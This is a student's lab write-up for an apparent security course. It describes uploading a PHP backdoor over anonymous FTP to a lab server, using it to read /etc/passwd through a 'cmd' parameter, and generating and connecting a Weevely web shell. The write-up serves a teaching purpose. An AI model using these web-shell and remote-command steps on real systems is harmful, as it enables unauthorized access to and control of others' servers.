##### Deliverable 1: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/e63fe575-0827-498e-9fa6-9bd0eaa9b0c5)

To do this I used the file: mayotte_backdoor3.php

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/1b7a192e-b85e-48aa-a3b9-06ef34ce7975)

* `ftp anonymous@10.0.5.25`
* `cd upload`
* `lcd [path to local directory that the backdoor lives in]`
* should see the file after running an `ls`:

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/c6e48ea4-7d5e-4296-bae1-641a60d67a8b)

Then I opened a firefox browser and searched: `http://10.0.5.25/upload/mayotte_backdoor3.php?cmd=cat+/etc/passwd`

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/cee578f7-8f10-4daf-9cdb-c4e3cf3f6b30)

Then I opened WireShark and used a port 80 capture filter and was able to follow the tcp stream and find the contents: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/74d80e12-7b39-40ab-836e-c49e96ffc744)

##### Deliverable 2: Weevely 

Using Weevely I generated a PHP backdoor: `weevely generate guest JM_weeve.php` 
* `guest` is the password I used, replace this with a new password
* `JM_weeve.php` is the file that I genereated too

Then I moved back to the 10.0.5.25 server and uploaded `jm_weeve.php`

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/023a8f87-b968-4f9c-9f96-e03146e69206)

Since the file is on our target server I went back to my local cmd line and ran: 

`weevely http://10.0.5.25/upload/JM_weeve.php guest`

* guest is just the password
* /upload/JM_Weeve is the location where the file resides on the ftp server

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/8c36d3cc-8a8a-44ae-8bce-5a688905ea98)

I then ran `id`, `whoami` and received expected output

##### Deliverable 3: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/2d34b4a5-5334-49ba-8dad-33e114d0dd67)


###### Reflection: 

I ran into a hiccup in part 1. I was trying to run the `cat+/etc/passwd` on 10.0.5.25 but kept receiving the file contents of mayotte_backdoor rather than the file actually executing.
 
The file: 

![image](https://github.com/Jacob-Mayotte/SEC335_Tech_Journal/assets/71035380/78d0bd53-7b54-4f63-90d9-2630283786cf)

The issue was that I was missing `php` after the `<?` at the start of the file. Once I changed this and ran this file it worked. 